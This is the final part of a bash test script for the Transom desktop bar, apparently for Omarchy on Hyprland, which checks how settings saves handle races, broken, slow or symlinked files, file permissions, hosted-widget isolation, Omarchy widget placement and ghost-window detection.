dd if="$dir/inplace.json" of="$cfgfile" conv=notrunc status=none; sleep 0.5
shown=$(st .autohide); sleep 1.8
check "the file edited in place while a click waits: the click still shown, then saved on top of the edit" \
  "$shown,$(file '[._inplace, .bar.autohide]' | tr -d ' \n'),$(st .problem)" 'true,["kept",true],'
# Missing while a click waits (a fresh install's first change), and read
# again meanwhile: the click still shows, then the save makes the file.
wt saveDelay 0 >/dev/null; rm "$cfgfile"; sleep 0.8
check "...(no file now)" "$(st .autohide),$([ -e "$cfgfile" ] || echo none)" "false,none"
wt saveDelay 1500 >/dev/null; ipc transom set bar '{"autohide": true}' >/dev/null; sleep 0.2
wt missingRead >/dev/null; shown=$(st .autohide); sleep 2
check "the file missing while a click waits: a read meanwhile still shows the click, then the save makes the file" \
  "$shown,$(file .bar.autohide)" "true,true"
check "...only in the folder it was read missing from (the save hands the writer that folder's identity)" \
  "$(tail -n 1 "$dir/writes" | cut -d' ' -f2 | grep -c -x -E -e '-@[0-9]+:[0-9]+')" "1"
wt saveDelay 0 >/dev/null; cp "$dir/before-wait.json" "$cfgfile"; sleep 0.8
# After a drop, the bar shows the file it found at once, and its binding
# never leaves: a click made then is bound to that file, so one put in
# place after the click doesn't get it either (#18670's rule; each read
# here takes 1 s, as under load).
printf '{ "_file": "a", "bar": { "locked": true }, "center": [{ "id": "tasks" }], "right": [{ "id": "tray" }] }\n' > "$dir/A.json"
printf '{ "_file": "b", "center": [{ "id": "tasks" }], "right": [{ "id": "tray" }] }\n' > "$dir/B.json"
printf '{ "_file": "c", "center": [{ "id": "tasks" }], "right": [{ "id": "tray" }] }\n' > "$dir/C.json"
cp "$dir/A.json" "$cfgfile"; sleep 0.8
check "...(the bar on file A, locked)" "$(st .locked)" "true"
wt saveDelay 1500 >/dev/null; touch "$dir/delay"
ipc transom set bar '{"autohide": true}' >/dev/null; sleep 0.2
cp "$dir/B.json" "$cfgfile.new"; mv "$cfgfile.new" "$cfgfile"
for _ in $(seq 60); do st '.problem' | grep -q 'another file' && break; sleep 0.1; done
shown=$(st .locked)
ipc transom set bar '{"pointerToWindow": true}' >/dev/null
cp "$dir/C.json" "$cfgfile.new"; mv "$cfgfile.new" "$cfgfile"; c0=$(cat "$cfgfile"); sleep 5; rm -f "$dir/delay"
check "a drop shows the file it found at once (B, not locked), never the old one's last layout" "$shown" "false"
check "...a click then, and another file put in place after it: that file untouched, and it's said" \
  "$([ "$(cat "$cfgfile")" = "$c0" ] && echo same),$(st '.problem | test("another file now")')" "same,true"
sleep 0.6
check "...and the notification says a change wasn't saved, not that the file has a problem" \
  "$(( $(grep -c "^notify-send -a Transom A change to Transom's settings wasn't saved .*another file now" "$dir/calls.txt") >= 1 )),$(grep -c "can't be saved" "$dir/calls.txt")" "1,0"
wt menuPage main >/dev/null
check "...and the bar menu says a change wasn't saved, not that changes are paused (nothing is)" \
  "$(wt menu | grep -c "A change wasn't saved"),$(wt menu | grep -c 'changes paused')" "1,0"
wt saveDelay 0 >/dev/null; cp "$dir/before-wait.json" "$cfgfile"; sleep 1.2
ipc transom set bar '{"autohide": null}' >/dev/null; sleep 0.8
check "...(the next click is the user's again)" "$(st .problem)" ""
# A save whose read was slow twice loses its change (said); a later save
# still gets its one retry.
touch "$dir/slow"; ipc transom set bar '{"autohide": true}' >/dev/null
for _ in $(seq 60); do st '.problem' | grep -q "couldn't be saved" && break; sleep 0.25; done
rm -f "$dir/slow"; sleep 6
rm -f "$dir/slowcount"; echo 1 > "$dir/slowat"; ipc transom set bar '{"locked": true}' >/dev/null; sleep 8; rm -f "$dir/slowat" "$dir/slowcount"
check "after a save lost to two slow reads, the next save's one slow read is tried again, and it's saved" "$(file .bar.locked),$(st .problem)" "true,"
ipc transom set bar '{"locked": null}' >/dev/null; sleep 0.8
# Before the first read the bar has only the defaults: a show, a hide or a
# change decided from them could undo what the file says, so each is
# refused and says why.
wt unread true >/dev/null
check "before the first read: show, hide and changes are refused, and say why" \
  "$(wt showHide true | cut -c1-7),$(wt showHide false | cut -c1-7),$(ipc transom set bar '{"locked": true}' | grep -c "hasn't been read yet")" "not yet,not yet,1"
wt unread false >/dev/null; sleep 0.3
check "...(nothing was saved)" "$(file .bar.locked)" "null"
# A file with bytes that aren't UTF-8 (a hand edit saved as Latin-1) is
# refused like any other that can't be read whole, and never saved over.
cp "$cfgfile" "$dir/before-latin.json"
printf '{ "_note": "caf\xe9", "center": [{ "id": "tasks" }], "right": [{ "id": "tray" }] }\n' > "$cfgfile"; sleep 0.8; l0=$(od -An -tx1 "$cfgfile" | tr -d ' \n')
ipc transom set bar '{"locked": true}' >/dev/null; sleep 0.8
check "a file with bytes that aren't UTF-8: said, and a click doesn't rewrite it" \
  "$(st '.problem | test("UTF-8")'),$([ "$(od -An -tx1 "$cfgfile" | tr -d ' \n')" = "$l0" ] && echo same)" "true,same"
cp "$dir/before-latin.json" "$cfgfile"; sleep 0.8
# The file broken for a moment just as a waiting change is saved (an
# editor's save caught half-written), then fine again: the lost change is
# still said, though the file reads fine by then.
cp "$cfgfile" "$dir/before-broken.json"
wt saveDelay 1500 >/dev/null; ipc transom set bar '{"autohideDelay": 77}' >/dev/null; sleep 0.3
printf '{ "center": [' > "$cfgfile"; sleep 1.6; cp "$dir/before-broken.json" "$cfgfile"; sleep 0.8
check "the file broken just as a waiting change is saved, then fine: the lost change is still said" \
  "$(st '.problem | test("couldn.t be saved")'),$(file .bar.autohideDelay)" "true,null"
wt saveDelay 0 >/dev/null; ipc transom set bar '{"autohideDelay": null}' >/dev/null; sleep 0.8
# A hosted widget's save is its whole settings, as on Omarchy's bar: a key
# it leaves out is removed (Omarchy's Elsewhen drops its home city that
# way); Transom's own switch for it stays.
cp "$cfgfile" "$dir/before-hosted.json"
ipc transom set omarchy.power '{"enabled": false, "a": 1, "b": 2}' >/dev/null; sleep 0.8
wt hostedSave omarchy.power "$(b64 '{"a": 3}')" >/dev/null; sleep 0.8
check "a hosted widget's save is its whole settings: a key it leaves out is removed, Transom's switch for it kept" \
  "$(file '[.. | objects | select(.id? == "omarchy.power")] | .[0] | [.a, .b, .enabled]')" '[3,null,false]'
check "...and only its own: a hosted widget can't save another widget's entry, or the bar's" \
  "$(wt hostedSaveAs omarchy.power bar "$(b64 '{"_hijack": 1}')"),$(sleep 0.8; file .bar._hijack)" "false,null"
cp "$dir/before-hosted.json" "$cfgfile"; sleep 0.8
# A file others can read (an editor's, a dotfile manager's): a save makes
# it private before the version it replaces is kept, so that version isn't
# kept readable for good.
chmod 644 "$cfgfile"; sleep 0.4; ipc transom set bar '{"_private": 1}' >/dev/null; sleep 1.2
newest=$(ls -t "$home"/.config/omarchy/.transom.json.kept-* | head -1)
check "a save over a file others can read: it and the version kept beside it are both private" "$(stat -c %a "$cfgfile"),$(stat -c %a "$newest")" "600,600"
ipc transom set bar '{"_private": null}' >/dev/null; sleep 0.8
# A broken file is read a few times, not again and again: it's made private
# only when it isn't (a chmod that changes nothing still makes a change
# event, which the watcher would read again).
: > "$dir/calls.txt"; printf '{ "center": [' > "$cfgfile"; sleep 2.5
check "a broken file is read a few times at most, never in a loop" "$(( $(grep -c 'read-capped' "$dir/calls.txt") <= 4 ))" "1"
cp "$dir/before-hosted.json" "$cfgfile"; sleep 0.8
# Reads too slow for a while (a busy login): said once they count, then the
# file is read again a few times, so it shows when the load has passed,
# without a click or a change to it.
cp "$cfgfile" "$dir/x.json"; touch "$dir/slow"; cp "$dir/x.json" "$cfgfile"
for _ in $(seq 60); do st '.problem' | grep -q 'took too long' && break; sleep 0.25; done
said=$(st '.problem | test("took too long")'); rm -f "$dir/slow"; sleep 9
check "reads too slow for a while: said, then read again without a click, and fine once they work" "$said,$(st .problem)" "true,"
# A drop with no read in hand on a bar that showed no file (the defaults):
# the defaults stay until the file that's there is read, never an older
# file's layout.
cp "$cfgfile" "$dir/before-l6.json"; ipc transom set bar '{"locked": true}' >/dev/null; sleep 0.8
rm "$cfgfile"; sleep 0.8
check "...(no file: the defaults shown)" "$(st .locked),$([ -e "$cfgfile" ] || echo none)" "false,none"
printf '{ "_race": "new", "center": [{ "id": "tasks" }], "right": [{ "id": "tray" }] }\n' > "$dir/race"; touch "$dir/delay"
ipc transom set bar '{"autohide": true}' >/dev/null
for _ in $(seq 80); do st '.problem' | grep -q 'another file' && break; sleep 0.05; done; shown=$(st .locked); sleep 2.5; rm -f "$dir/delay" "$dir/race"
check "a drop on a bar that showed no file shows the defaults until the new file is read, never an older file's layout" "$shown" "false"
cp "$dir/before-l6.json" "$cfgfile"; sleep 1.2
ipc transom set bar '{"locked": null}' >/dev/null; sleep 0.8
# A change something waits on writes at once, though others wait for their
# quiet moment: "Transom settings…" on no file makes it from the defaults,
# then opens it.
rm "$cfgfile"; sleep 0.8; wt saveDelay 1500 >/dev/null; : > "$dir/calls.txt"
wt openFile >/dev/null; sleep 0.7
check "a change something waits on (the file made to be opened) is written at once, not after the quiet moment" \
  "$([ -e "$cfgfile" ] && echo made),$(grep -c -x -F "omarchy-launch-editor $cfgfile" "$dir/calls.txt")" "made,1"
wt saveDelay 0 >/dev/null; cp "$dir/before-l6.json" "$cfgfile"; sleep 1
# A file the save can't use that the watcher never saw (behind a replaced
# symlink): the save's own read refuses it, and nothing is written over.
printf '{ "center": [{ "id": "tasks" }], "right": [{ "id": "tray" }] }\n' > "$dir/target3.json"
rm -f "$cfgfile"; ln -s "$dir/target3.json" "$cfgfile"; sleep 0.6
rm "$cfgfile"; printf '{ "bar": { "locked": true } }\n' > "$cfgfile"; chmod 200 "$cfgfile"; sleep 0.6
ipc transom set bar '{"autohide": true}' >/dev/null; sleep 4.5
chmod 644 "$cfgfile"
check "an unreadable file the watcher never saw: the save's own read refuses it (twice)" "$(file .bar),$(st '.problem | test("couldn.t be read")')" '{"locked":true},true'
printf '{ "center": [{ "id": "tasks" }], "right": [{ "id": "tray" }] }\n' > "$cfgfile"; sleep 0.6
ipc transom set bar '{"locked": false}' >/dev/null; sleep 0.6

# A save's read past its deadline (under load), once: tried again a moment
# later, and the change is written.
printf '{ "center": [{ "id": "tasks" }], "right": [{ "id": "tray" }] }\n' > "$cfgfile"; sleep 0.6
rm -f "$dir/slowcount"; echo 1 > "$dir/slowat"
ipc transom set bar '{"autohide": true}' >/dev/null; sleep 6.5; rm -f "$dir/slowat"
check "a save whose read was too slow once: tried again, and written" "$(file .bar.autohide),$(st .problem)" "true,"
# Every read past its deadline: nothing is written (taken for "no file", the
# defaults would be written over the file), and the lost change is said
# until a save works, even once the file reads fine again.
cp "$cfgfile" "$dir/before-slow.json"; touch "$dir/slow"
ipc transom set bar '{"autohide": false}' >/dev/null; sleep 7.5
check "a save whose read is too slow twice: nothing written, the change said lost" "$(cmp -s "$dir/before-slow.json" "$cfgfile" && echo same),$(st '.problem | test("couldn.t be saved.*took too long")'),$(st .autohide)" "same,true,true"
rm "$dir/slow"; sleep 4.5
check "...and still said once the file reads fine (it wasn't the file)" "$(st '.problem | test("couldn.t be saved")')" "true"
ipc transom set bar '{"autohide": false}' >/dev/null; sleep 0.8
check "...until a save works" "$(st .problem),$(file .bar.autohide)" ",false"

# The read for the bar after a save, only too slow: the save stands (it
# was written), and that read is tried again.
rm -f "$dir/slowcount"; echo 2 > "$dir/slowat"; ipc transom set bar '{"autohide": true}' >/dev/null; sleep 3.5; rm -f "$dir/slowat"; sleep 0.5
check "a save whose following read for the bar was too slow isn't said to have failed" "$(st .problem),$(file .bar.autohide)" ",true"
# Text beyond ASCII is written whole (its length counted in bytes).
ipc transom set bar "$(printf '{"_note": "caf\xc3\xa9 \xe2\x9c\x93 \xf0\x9f\x98\x80"}')" >/dev/null; sleep 0.8
check "text beyond ASCII is saved whole" "$(st .problem),$(file ._note),$(file .bar._note)" ",null,\"café ✓ 😀\""
ipc transom set bar '{"_note": null}' >/dev/null; sleep 0.8

# The asynchronous save's promises: a change shows at once; one made while
# a save runs shows at once too, stays shown when the first save ends, and
# both are written. (Each read takes 1 s here.)
printf '{ "center": [{ "id": "tasks" }], "right": [{ "id": "tray" }] }\n' > "$cfgfile"; sleep 0.6
touch "$dir/delay"
ipc transom set bar '{"autohide": true}' >/dev/null
check "a change shows at once, before it's written" "$(st .autohide),$(file .bar.autohide)" "true,null"
sleep 0.3; ipc transom set bar '{"locked": true}' >/dev/null; sleep 0.3
check "...one made while a save runs shows at once too" "$(st .locked)" "true"
# Timed from the first write (about 1 s in): the second save's own read
# then takes a second. A fixed sleep from the start left too little room
# for the qs ipc calls' own time.
for _ in $(seq 50); do [ "$(file .bar.autohide)" = "true" ] && break; sleep 0.1; done; sleep 0.3
check "...and stays shown when the first save ends (it's still to be written)" "$(st .locked),$(file .bar.locked)" "true,null"
rm "$dir/delay"; sleep 2.5
check "...and both are written" "$(file '[.bar.autohide, .bar.locked]')" "[true,true]"
check "the settings file is private to the user's account after a save (0600)" "$(stat -c %a "$cfgfile")" "600"
# A symlinked settings file (a dotfile manager's): a save keeps the link.
cp "$cfgfile" "$dir/linked.json"; rm "$cfgfile"; ln -s "$dir/linked.json" "$cfgfile"; sleep 0.6
ipc transom set bar '{"reveal": "slide"}' >/dev/null; sleep 0.8
check "a symlinked settings file stays a link; the save lands in its file" "$(readlink "$cfgfile"),$(jq -r .bar.reveal "$dir/linked.json")" "$dir/linked.json,slide"
rm "$cfgfile"; cp "$dir/linked.json" "$cfgfile"; ipc transom set bar '{"reveal": null}' >/dev/null; sleep 0.8

# A list change is made on the list as the file has it when it's saved, not
# as the bar shows it (#17590): a hand edit the bar hasn't read yet (its
# read takes 1 s here) is kept.
printf '{ "left": [{ "id": "quicklaunch", "apps": ["foot"] }], "center": [{ "id": "tasks" }], "right": [{ "id": "tray", "hidden": ["one"] }] }\n' > "$cfgfile"; sleep 0.8
touch "$dir/delay"
printf '{ "left": [{ "id": "quicklaunch", "apps": ["foot", "hand"] }], "center": [{ "id": "tasks" }], "right": [{ "id": "tray", "hidden": ["one", "hand"] }] }\n' > "$cfgfile"
wt pinQL zed >/dev/null; wt hideTray two >/dev/null
rm "$dir/delay"; sleep 3
check "a list change goes on the list in the file, keeping a hand edit the bar hadn't read yet" "$(file '[.left[0].apps, .right[0].hidden]')" '[["foot","hand","zed"],["one","hand","two"]]'

# A read helper that hangs without even its deadline (as if it never got
# going) is given up on by CappedRead's backstop and tried again: nothing
# stays waiting on it.
touch "$dir/hang"; printf '{ "bar": { "autohide": false }, "center": [{ "id": "tasks" }], "right": [{ "id": "tray" }] }\n' > "$cfgfile"; sleep 6
rm "$dir/hang"; waitst .autohide false
check "a read that hangs: given up on, tried again, and the edit shows" "$(st .autohide),$(st .problem)" "false,"
check "set answers that it's saving, not that it saved" "$(ipc transom set bar '{"autohide": false}' | cut -c1-7)" "saving:"
sleep 0.6

# shell.json (the plugins list) is read the same way.
jq '.plugins = []' "$home/.config/omarchy/shell.json" > "$dir/s.tmp" && mv "$dir/s.tmp" "$home/.config/omarchy/shell.json"; sleep 0.6
warned=$(st .warn)
mv "$home/.config/omarchy/shell.json" "$dir/shell.json.kept"; mkfifo "$home/.config/omarchy/shell.json"; sleep 0.6
start=$(date +%s%N); warn=$(st .warn); took=$(( ($(date +%s%N) - start) / 1000000 ))
check "shell.json a pipe: no plugins list (no warning), and the shell still answers" "$warned,$warn,$((took < 1000))" "true,false,1"
rm "$home/.config/omarchy/shell.json"; mv "$dir/shell.json.kept" "$home/.config/omarchy/shell.json"
# Omarchy's default agent: its folder appears only once an agent is picked.
# Omarchy makes its defaults folder for other things too (dictation): with
# no agent file in it, files saved elsewhere in ~/.config/omarchy read
# nothing.
mkdir -p "$home/.config/omarchy/defaults"; printf 'x' > "$home/.config/omarchy/defaults/dictation"; sleep 0.8
: > "$dir/calls.txt"
for n in 1 2 3; do printf '{}' > "$home/.config/omarchy/other.tmp"; mv "$home/.config/omarchy/other.tmp" "$home/.config/omarchy/other.json"; sleep 0.2; done; sleep 0.4
check "a defaults folder with no agent file: files saved elsewhere in ~/.config/omarchy don't read it" "$(grep -c 'read-capped .*/defaults/agent' "$dir/calls.txt")" "0"
printf 'claude\n' > "$home/.config/omarchy/defaults/agent"; waitst .agent claude
check "the agent file, made in that folder after start-up, is read" "$(st .agent)" "claude"
printf '../../x\n' > "$home/.config/omarchy/defaults/agent"; waitst .agent ""
check "...and an id that isn't one is none" "$(st .agent)" ""

# Once the agent's folder is there, its watch is dropped: it fired for
# every file saved anywhere in ~/.config/omarchy.
: > "$dir/calls.txt"
for n in 1 2 3; do printf '{}' > "$home/.config/omarchy/other.tmp"; mv "$home/.config/omarchy/other.tmp" "$home/.config/omarchy/other.json"; sleep 0.2; done; sleep 0.4
check "files saved elsewhere in ~/.config/omarchy don't read the agent file" "$(grep -c 'read-capped .*/defaults/agent' "$dir/calls.txt")" "0"

# A hosted widget's summons reach omarchy-shell's command line with only
# display payloads; the network panel's carry the Wi-Fi network's name.
: > "$dir/calls.txt"
wt summon omarchy.speedtest "$(b64 '{"connection":"Home network"}')" >/dev/null
wt summon omarchy.wifiqr "$(b64 '{"iface":"wlan0","ssid":"Home network"}')" >/dev/null
wt summon omarchy.osd "$(b64 '{"icon":"brightness","value":40}')" >/dev/null; sleep 0.8
check "a hosted widget's summon: the network's name never on the command line, an OSD's value is" \
  "$(grep -c 'Home network' "$dir/calls.txt"),$(grep -c '^omarchy-shell -q shell summon omarchy.speedtest {}$' "$dir/calls.txt"),$(grep -c 'summon omarchy.osd {"icon":"brightness","value":40}' "$dir/calls.txt")" "0,1,1"
check "...each through the omarchy-shell runner, under a deadline" "$(grep -c '^timeout -k 1 5 omarchy-shell' "$dir/calls.txt")" "3"

# Omarchy 4.6 builds a widget only while its own bar has it. A click on the
# menu's "Omarchy widgets" page puts one it hasn't built first in the top
# bar's drawer, by Omarchy's own command, then marks that entry as
# Transom's (setBarWidget placedBy), once the layout shows it arrived. Only
# a marked entry, the drawer's only copy, is ever taken out again. Clicked
# on the real menu (BarMenu.qml), against Omarchy's own rules (omarchyDoes).
asked() { grep -E '^omarchy-shell ' "$dir/calls.txt" | sed 's/^omarchy-shell shell //' | paste -sd'|'; }
# Just each command and its widget.
verbs() { grep -E '^omarchy-shell ' "$dir/calls.txt" | cut -d' ' -f3,4 | paste -sd'|'; }
row() { wt menu | grep -E "^(✓ )?$1(  |\$)"; }
click() { : > "$dir/calls.txt"; wt menuClick "$1" "${2:-1}" >/dev/null; sleep 1.6; }
layout() { wt moreLayout "$(b64 "$1")" >/dev/null; }
drawer() { layout "{\"tray\":[$(printf '{"id":"%s"},' "$@" | sed 's/,$//')]}"; }
answers() { echo "$1" > "$dir/omarchy"; }
mine='"placedBy":"io.github.cwilliams5.transom"'
answers acts
printf '{ "center": [{ "id": "tasks" }], "right": [{ "id": "omarchy.power" }, { "id": "tray" }] }\n' > "$cfgfile"; drawer omaplug
wt catalogue "omarchy.agents,omarchy.clock,omarchy.network,omarchy.power,omarchy.tray,+omarchy.weather" >/dev/null; wt host omarchy.clock >/dev/null; sleep 0.8
check "the menu counts this bar's blank widgets" "$(row 'Omarchy widgets')" "Omarchy widgets  · 1 blank"
wt menuClick "Omarchy widgets" 1 >/dev/null; sleep 0.2
check "its page: each of Omarchy's widgets but Agents, what a click does, and why" "$(wt menu | paste -sd'|'),$(wt menuNote)" \
  "‹  Omarchy widgets|omarchy.clock  · adds to the drawer|omarchy.network  · adds to the drawer|✓ omarchy.power  · blank, click to fix|omarchy.weather,true"
click omarchy.clock
check "ticking one Omarchy hasn't built: first in the top bar's drawer, marked as Transom's once it's there, and it shows here" \
  "$(asked) $(wt drawer),$(row omarchy.clock),$(wt host omarchy.clock)" \
  "putBarWidget omarchy.clock {\"section\":\"tray\",\"index\":0}|setBarWidget omarchy.clock placedBy \"io.github.cwilliams5.transom\" {\"section\":\"tray\"} omarchy.clock* omaplug,✓ omarchy.clock  · top bar's drawer,true"
click omarchy.clock
check "unticking it takes it out of the drawer too" "$(asked) $(wt drawer),$(row omarchy.clock)" "setPluginEnabled omarchy.clock false omaplug,omarchy.clock  · adds to the drawer"
click omarchy.power
check "one that's blank: a click fixes it, and it stays ticked" "$(verbs),$(wt drawer),$(row omarchy.power)" "putBarWidget omarchy.power|setBarWidget omarchy.power,omarchy.power* omaplug,✓ omarchy.power  · top bar's drawer"
wt menuPage main >/dev/null; check "...and the menu has none to count" "$(row 'Omarchy widgets')" "Omarchy widgets"; wt menuPage omarchy >/dev/null
layout "{\"tray\":[{\"id\":\"omarchy.network\"},{\"id\":\"omarchy.power\",$mine}]}"; click omarchy.network; both="$(asked)"; click omarchy.network
check "one the user put in the drawer (no mark), another of Transom's beside it: ticked and unticked here, left there" "$both,$(asked),$(wt drawer)" ',,omarchy.network omarchy.power*'
click omarchy.power 2
check "a double click: still ticked, still in the drawer, still marked" "$(asked),$(row omarchy.power),$(wt drawer)" ",✓ omarchy.power  · top bar's drawer,omarchy.network omarchy.power*"
check "\"omarchy-shell transom widgets\" says the same" "$(ipc transom widgets | jq -c '[.[] | [(.id | ltrimstr("omarchy.")), .bottomBar, .topBar, .drawer, .placedByTransom, .blank]]')" \
  '[["clock",false,false,false,false,false],["network",false,true,true,false,false],["power",true,true,true,true,false],["weather",false,false,false,false,false]]'
answers fails; click omarchy.power
check "unticked, but Omarchy didn't take it out: still there, still marked" "$(asked),$(wt drawer)" 'setPluginEnabled omarchy.power false,omarchy.network omarchy.power*'
answers acts; click omarchy.power; click omarchy.power
check "...so the next time it's unticked it goes" "$(asked),$(wt drawer)" 'setPluginEnabled omarchy.power false,omarchy.network'
layout "{\"left\":[{\"id\":\"omarchy.power\",$mine}]}"; click omarchy.power; click omarchy.power
check "one Transom put in the drawer, moved onto the top bar by the user: unticked here, left there" "$(asked),$(row omarchy.power)" ',omarchy.power  · top bar'
layout "{\"left\":[{\"id\":\"omarchy.power\"}],\"tray\":[{\"id\":\"omarchy.power\",$mine}]}"; click omarchy.power; click omarchy.power
check "...or a copy of the user's on show beside Transom's in the drawer (Omarchy would take the first): left there" "$(asked),$(row omarchy.power)" ',omarchy.power  · top bar'
drawer omaplug; answers refuses; click omarchy.clock
check "Omarchy answers \"ok\" and adds nothing (a clone is on its bar): nothing marked, and the row says so" "$(verbs),$(wt drawer),$(row omarchy.clock)" "putBarWidget omarchy.clock,omaplug,✓ omarchy.clock  · blank, not added"
check "...the widgets command too" "$(ipc transom widgets | jq -c '.[0] | [.bottomBar, .blank]')" '[true,true]'
click omarchy.clock
check "...a click then takes it off this bar, asking nothing" "$(asked),$(row omarchy.clock)" ",omarchy.clock  · adds to the drawer"
answers fails; click omarchy.clock; drawer omarchy.clock; answers acts; click omarchy.clock
check "Omarchy not answering, then the user puts it in the drawer: theirs (no mark), so unticking leaves it there" "$(asked),$(wt drawer),$(row omarchy.clock)" ",omarchy.clock,omarchy.clock  · top bar's drawer"
drawer omaplug; answers lands; click omarchy.clock
check "done, though its command failed (past the deadline): marked all the same, from what the layout shows" "$(wt drawer)" 'omarchy.clock* omaplug'
answers acts; click omarchy.clock; click omarchy.weather
check "one that's built anyway (Omarchy 4.5 builds them all): only this bar changes" "$(asked),$(row omarchy.weather)" ",✓ omarchy.weather"
# Put in the drawer, but the mark doesn't take (the command fails or is
# dropped): asked once more, then said, since unticking couldn't take it
# out again; unticked, it's left there.
drawer omaplug; answers markfails; click omarchy.clock; sleep 1
check "put in the drawer but the mark doesn't take: asked once more, then said" \
  "$(verbs),$(wt drawer),$(grep -c "^notify-send .*isn't marked" "$dir/calls.txt")" "putBarWidget omarchy.clock|setBarWidget omarchy.clock|setBarWidget omarchy.clock,omarchy.clock omaplug,1"
answers acts; click omarchy.clock
check "...and unticked, it's left there (it isn't Transom's to take out)" "$(asked),$(wt drawer)" ",omarchy.clock omaplug"
drawer omaplug
touch "$dir/full"; click omarchy.clock; sleep 1; rm "$dir/full"
check "a change that couldn't be saved asks Omarchy for nothing" "$(asked),$(wt drawer)" ",omaplug"
wt catalogue "+omarchy.clock,+omarchy.weather" >/dev/null
check "with every one built, the page has nothing to explain" "$(wt menuNote)" "false"
rm "$dir/omarchy"; wt menuPage main >/dev/null
# Omarchy's Agents widget is never hosted, even typed into the file: its
# copy would run its own usage updates with this bar's settings, not the
# provider choices made on the top bar's.
wt catalogue "omarchy.agents,+omarchy.clock" >/dev/null; sleep 0.2
check "Omarchy's Agents widget is never hosted, even typed into the file, and that's said once" \
  "$(wt url omarchy.agents),$(wt url omarchy.agents),$(grep -c "omarchy.agents isn't hosted here" "$dir/log.txt")" ",,1"

# An app is started through gtk-launch with "--" before its id, so an id
# can never be read as one of its options.
: > "$dir/calls.txt"; wt launch transom-test >/dev/null; sleep 0.3
check "an app starts through gtk-launch, its id after \"--\"" "$(grep -c -- '^uwsm-app -- gtk-launch -- transom-test.desktop$' "$dir/calls.txt")" "1"

check "no QML errors in the rest either" "$(qml_errors)" ""

# A window Quickshell keeps after it closed (its refresh never removes one):
# after a burst of windows opening or closing, Hyprland's own list is asked,
# and a window Quickshell had then that the list doesn't have is left off
# the bar. Only a clean answer counts.
printf '[{"address": "0x1"}, {"address": "0x3"}]' > "$dir/clients"; : > "$dir/calls.txt"
wt windowCheck "0x1 0x2 0x3" >/dev/null; sleep 0.5
check "a window Hyprland doesn't list is a ghost, left off the bar" "$(wt ghosts)" "0x2"
check "...asked once, under a deadline that wraps the whole read, its output capped" \
  "$(grep -c '^hyprctl -j clients$' "$dir/calls.txt"),$(grep -c '^timeout -k 1 2 bash' "$dir/calls.txt"),$(grep -c 'head -c' "$dir/repo/src/Service.qml")" "1,1,1"
printf '[{"address": "0x1"}]' > "$dir/clients"; touch "$dir/clientsfail"; wt windowCheck "0x1 0x2 0x3" >/dev/null; sleep 0.5
check "...an answer from a run that failed changes nothing (output only after a clean exit)" "$(wt ghosts)" "0x2"
rm "$dir/clientsfail"; printf 'hyprctl: no socket' > "$dir/clients"; wt windowCheck "0x1 0x2 0x3" >/dev/null; sleep 0.5
check "...nor one that isn't a list of windows (a failed query is no answer)" "$(wt ghosts)" "0x2"
printf '[{"address": "0x1"}, {"address": "0x2"}, {"address": "0x3"}]' > "$dir/clients"; wt windowCheck "0x1 0x2 0x3" >/dev/null; sleep 0.5
check "...and one Hyprland lists again is shown again" "$(wt ghosts)" ""
printf '[]' > "$dir/clients"; printf 1 > "$dir/clientsdelay"; wt windowCheck "0x7" >/dev/null; sleep 0.2; wt windowCheck "0x8" >/dev/null; rm -f "$dir/clientsdelay"; sleep 1.8
# (The second asks again afterwards about the windows Quickshell lists
# then, none here, so the first answer's ghost doesn't stand.)
check "...one asked while one runs (its answer slow) is asked once more afterwards, with what's there then" "$(wt ghosts)" ""
# A window opening at a ghost's address (Hyprland reuses them, and
# Quickshell revives the ghost's object) is real: shown at once, and a
# check asked before it opened doesn't hide it again.
printf '[{"address": "0x1"}]' > "$dir/clients"; wt windowCheck "0x1 0x2" >/dev/null; sleep 0.5
check "...(0x2 a ghost)" "$(wt ghosts)" "0x2"
wt windowOpened 2 >/dev/null
check "a window opening at a ghost's address is shown at once" "$(wt ghosts)" ""
printf 1 > "$dir/clientsdelay"; wt windowCheck "0x1 0x2" >/dev/null; sleep 0.2; wt windowOpened 2 >/dev/null; sleep 1.6; rm -f "$dir/clientsdelay"
check "...and a check asked before it opened doesn't hide it again" "$(wt ghosts)" ""
printf '[]' > "$dir/clients"; wt windowCheck "" >/dev/null; sleep 0.5

# A drop holds every item where it's seen until the reorder lands, then
# eases each into place (the frame itself is checked live: no bar offscreen).
wt settleStart "$(b64 '{"0xa": 100, "0xb": 40}')" 0xa >/dev/null
check "a drop: held where each item is seen (an item now laid out at 80 is 20 from it), the dropped one on top" \
  "$(wt settleState 0xa 80 | jq -c '[.holding, .easing, .dropped, .offset]')" '[true,false,"0xa",20]'
check "...an item it didn't see isn't moved, and no inherited name counts as one" "$(wt settleState constructor 5 | jq -c .offset),$(wt settleState 0xc 5 | jq -c .offset)" "0,0"
sleep 0.9
check "...then the hold ends and every item eases to its place" "$(wt settleState 0xa 80 | jq -c '[.holding, .easing]')" '[false,true]'
sleep 0.9
check "...and the easing ends" "$(wt settleState 0xa 80 | jq -c '[.holding, .easing]')" '[false,false]'

# "Transom settings…" opens the file in Omarchy's default editor, by a
# command Omarchy has (4.6 dropped the one 4.5 had for config files).
: > "$dir/calls.txt"; wt openFile >/dev/null; sleep 0.5
check "the settings file opens in Omarchy's editor" "$(grep -c -x -F "omarchy-launch-editor $cfgfile" "$dir/calls.txt")" "1"

[ $fail = 0 ] || { echo "--- shell log (last 30 lines)"; tail -30 "$dir/log.txt"; }
exit $fail
